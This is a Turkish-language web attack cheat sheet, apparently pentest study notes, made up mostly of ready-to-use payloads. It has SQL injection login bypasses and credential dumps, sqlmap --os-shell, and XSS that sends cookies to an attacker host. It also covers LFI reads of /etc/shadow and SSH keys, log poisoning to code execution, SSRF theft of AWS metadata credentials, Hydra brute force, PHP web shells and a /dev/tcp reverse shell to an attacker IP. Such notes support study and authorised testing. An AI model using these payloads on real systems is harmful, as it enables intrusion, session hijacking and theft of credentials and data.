# 🌐 Web Uygulama Güvenliği

> OWASP Top 10, SQL Injection, XSS, LFI/RFI, SSRF, IDOR, XXE ve diğer web açıklarının tespiti ve sömürülmesi.

---

## 📋 OWASP Top 10 (2021)

```text
A01 - Broken Access Control      → Yetki kontrolü eksikliği
A02 - Cryptographic Failures     → Zayıf şifreleme
A03 - Injection                  → SQLi, XSS, Command Injection
A04 - Insecure Design            → Güvensiz tasarım
A05 - Security Misconfiguration  → Yanlış yapılandırma
A06 - Vulnerable Components      → Eski/açık bileşenler
A07 - Auth Failures              → Kimlik doğrulama hataları
A08 - Software & Data Integrity  → Güvensiz güncelleme
A09 - Logging Failures           → Yetersiz loglama
A10 - SSRF                       → Sunucu taraflı istek sahteciliği
```

---

## 🧰 Burp Suite

```bash
# Burp Suite başlat
burpsuite &

# Proxy ayarı:
# Tarayıcı → Manuel Proxy → 127.0.0.1:8080
# Burp → Proxy → Intercept is ON

# Temel kullanım:
# Proxy    → HTTP trafiğini yakala/değiştir
# Repeater → İstekleri tekrar gönder/dene
# Intruder → Brute-force, fuzzing
# Scanner  → Otomatik zafiyet tarama (Pro)
# Decoder  → Base64, URL, HTML encode/decode
```

---

## 💉 SQL Injection (SQLi)

### Manuel Tespit

```text
Test vektörleri:
  '                    → Syntax hatası
  ''                   → Hata yok
  ' OR '1'='1          → Her zaman true (auth bypass)
  ' OR '1'='1'--       → Yorum ile kapat
  ' OR 1=1--
  1' ORDER BY 1--      → Sütun sayısı tespiti
  1' ORDER BY 3--      → 3'te hata → 2 sütun var
  1' UNION SELECT NULL,NULL--   → UNION test
  1' UNION SELECT 1,2--         → Hangi sütun görünür?
```

```bash
# URL'de test
http://hedef.com/urun.php?id=1'
http://hedef.com/urun.php?id=1 OR 1=1--
http://hedef.com/urun.php?id=1' UNION SELECT 1,2,3--

# Login bypass
Kullanıcı Adı: admin'--
Parola: herhangi

# UNION tabanlı veri çekme
' UNION SELECT 1,database(),3--         # Veritabanı adı
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT 1,group_concat(username,':',password),3 FROM users--
```

### SQLMap ile Otomatik

```bash
# Temel
sqlmap -u "http://hedef.com/urun.php?id=1"

# POST isteği
sqlmap -u "http://hedef.com/login" --data="user=admin&pass=123"

# Cookie ile
sqlmap -u "http://hedef.com/profil" --cookie="session=abc123"

# Burp isteğini kullan
sqlmap -r istek.txt

# Veritabanlarını listele
sqlmap -u "http://hedef.com/?id=1" --dbs

# Tabloları listele
sqlmap -u "http://hedef.com/?id=1" -D hedefdb --tables

# Veri çek
sqlmap -u "http://hedef.com/?id=1" -D hedefdb -T users --dump

# OS komut çalıştır (--os-shell)
sqlmap -u "http://hedef.com/?id=1" --os-shell

# WAF bypass
sqlmap -u "http://hedef.com/?id=1" --tamper=space2comment,charencode
```

---

## ⚡ Cross-Site Scripting (XSS)

```javascript
// Temel payload'lar
<script>alert(1)</script>
<script>alert('XSS')</script>
"><script>alert(1)</script>
'><script>alert(1)</script>

// Filtre bypass
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
<input onfocus=alert(1) autofocus>
<details open ontoggle=alert(1)>

// Cookie çalma
<script>document.location='http://saldirgan.com/steal.php?c='+document.cookie</script>
<img src=x onerror="fetch('http://saldirgan.com/?c='+btoa(document.cookie))">

// XSS türleri
// Reflected  → URL'den, kalıcı değil
// Stored     → Veritabanına yazılmış, kalıcı
// DOM-based  → Client-side JavaScript'te
```

---

## 📁 Local/Remote File Inclusion (LFI/RFI)

```bash
# LFI tespiti
http://hedef.com/sayfa.php?dosya=hakkimizda
http://hedef.com/sayfa.php?dosya=../etc/passwd
http://hedef.com/sayfa.php?dosya=....//....//etc/passwd
http://hedef.com/sayfa.php?dosya=%2F%2F%2Fetc%2Fpasswd  # URL encode
http://hedef.com/sayfa.php?dosya=php://filter/convert.base64-encode/resource=index.php

# Hedef dosyalar
../etc/passwd
../etc/shadow
../etc/hosts
../var/log/apache2/access.log    # Log poisoning!
../proc/self/environ
../var/www/html/config.php
../home/kullanici/.ssh/id_rsa

# Log Poisoning → RCE
# 1. User-Agent'a PHP kodu yaz
curl -A "<?php system($_GET['cmd']); ?>" http://hedef.com/
# 2. Log dosyasını oku + cmd parametresi
http://hedef.com/?dosya=../var/log/apache2/access.log&cmd=id

# RFI (uzak dosya dahil etme)
http://hedef.com/?dosya=http://saldirgan.com/shell.txt
```

---

## 🔁 IDOR (Insecure Direct Object Reference)

```bash
# Örnek açık
http://hedef.com/profil?id=1337      # Kendi profilin
http://hedef.com/profil?id=1338      # Başkasının profili!

# Fatura görüntüle
http://hedef.com/fatura/12345
http://hedef.com/fatura/12344        # Başkasının faturası!

# API endpoint'lerde
GET /api/v1/users/1337/bilgiler
GET /api/v1/users/1/bilgiler         # Admin!

# Burp Intruder ile sıralı ID deneme
# Payload: 1-10000 arasında sayılar
```

---

## 🌍 SSRF (Server-Side Request Forgery)

```bash
# Tespit
# URL parametresine iç ağ adresi ver
http://hedef.com/fetch?url=http://127.0.0.1/admin
http://hedef.com/resim?url=http://192.168.1.1/

# Cloud metadata (AWS)
http://hedef.com/fetch?url=http://169.254.169.254/latest/meta-data/
http://hedef.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Bypass
http://0.0.0.0/admin
http://127.1/admin
http://[::1]/admin
http://2130706433/  # 127.0.0.1'in ondalık hali
http://localhost/admin
```

---

## 🔓 Kimlik Doğrulama Saldırıları

```bash
# Hydra ile HTTP brute-force
hydra -l admin -P /usr/share/wordlists/rockyou.txt hedef.com http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# CSRF token olmayan login
hydra -l admin -P pass.txt http-get://hedef.com/

# JWT analizi
# jwt.io → token yapıştır, payload gör
# Algoritma: none saldırısı
echo -n '{"alg":"none","typ":"JWT"}' | base64
echo -n '{"user":"admin","role":"admin"}' | base64
# Header.payload. (imza yok)

# Şifremi unuttum → Token manipülasyonu
# Kendi reset token'ını al, başkasının emaili ile kullan
```

---

## 📂 Dizin ve Dosya Keşfi

```bash
# Gobuster
gobuster dir -u http://hedef.com -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 50
gobuster dir -u http://hedef.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,js,bak
gobuster dns -d hedef.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

# ffuf
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://hedef.com/FUZZ
ffuf -w wordlist.txt -u http://hedef.com/FUZZ -mc 200,301,302,403

# feroxbuster (Rust, çok hızlı)
feroxbuster -u http://hedef.com -w /usr/share/seclists/Discovery/Web-Content/common.txt

# dirb (klasik)
dirb http://hedef.com /usr/share/wordlists/dirb/common.txt
```

---

## 🐚 Web Shell

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>
<?php passthru($_GET['cmd']); ?>

# Kullanım
http://hedef.com/uploads/shell.php?cmd=id
http://hedef.com/uploads/shell.php?cmd=whoami
http://hedef.com/uploads/shell.php?cmd=cat+/etc/passwd

# Reverse shell tetikle
http://hedef.com/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/SALDIRGAN_IP/4444+0>%261'
```

---

## 🎯 Özet

```diff
+ OWASP Top 10 web açıklarının evrensel rehberidir
+ SQLMap otomatik SQLi tespiti ve sömürüsü için standart araç
+ XSS → Cookie çalma, phishing, keylogger yükleme
+ LFI → /etc/passwd okunabiliyorsa log poisoning ile RCE'ye çevir
+ IDOR → Sıralı ID'leri dene, yetki kontrolü var mı?
+ SSRF → Cloud metadata endpoint (169.254.169.254) ile kimlik bilgisi çal
+ Gobuster / ffuf gizli dizin ve dosyaları bulur
+ Burp Suite tüm web testlerinin merkezi aracıdır
```
